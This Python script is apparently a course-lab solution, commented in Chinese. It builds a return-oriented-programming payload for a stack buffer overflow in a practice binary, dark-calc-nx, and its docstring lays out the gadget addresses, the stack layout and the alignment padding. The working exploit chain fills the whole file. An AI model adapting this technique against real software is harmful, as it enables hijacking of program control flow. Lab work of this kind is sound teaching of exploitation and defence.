#!/usr/bin/env python3
"""Task 6: build the ROP payload for attack/dark-calc-nx.

dark-calc-nx 的保护：非 PIE（代码地址固定）、NX（GNU_STACK=RW，栈不可执行）、
没有 canary、也没有 dark-calc 里的 __wrap_main/init_fixed_stack（栈地址随 ASLR）。
所以不能再执行栈上代码，但可以用 .text 里现成的 gadget 拼出：
    pop rdi ; ret  ->  rdi = 4  ->  grade_eval(4)

gadget 全部来自 0x4019d0–0x401ae3 的 __libc_csu_init：
    0x401a32: 41 5f            pop r14 / \x41 与 \x5f 错位后从 0x401a33 读
    0x401a33: 5f c3            pop rdi ; ret
    0x401a34: c3               ret（补 8 字节、修正栈对齐）

栈帧（input）：expression[16] / Saved RBP(8) / Return Address(8)，
payload 只有代码地址，不含任何栈地址 —— ASLR 不影响本方案。

链（每行 8 字节）：
    [pop rdi]            <- input 的返回地址
    [4]                  <- rdi = 4
    [ret]                <- 对齐：让 grade_eval 入口满足 rsp % 16 == 8
    [grade_eval]         <- 打印 "Hope A will be your grade!"
    [ret]                <- 对齐：让 main 入口满足 rsp % 16 == 8
    [main]               <- 回到主循环，gets() 读到 EOF -> 打印 answer -> exit(0)
"""
import struct
import sys

POP_RDI = 0x401A33   # pop rdi ; ret
RET = 0x401A34       # ret
GRADE_EVAL = 0x401978
MAIN = 0x4019B4


def p64(value):
    return struct.pack("<Q", value)


chain = (
    p64(POP_RDI)
    + p64(4)
    + p64(RET)
    + p64(GRADE_EVAL)
    + p64(RET)
    + p64(MAIN)
)

payload = b"A" * 16 + b"B" * 8 + chain
assert len(payload) == 72
assert b"\n" not in payload

sys.stdout.buffer.write(payload)
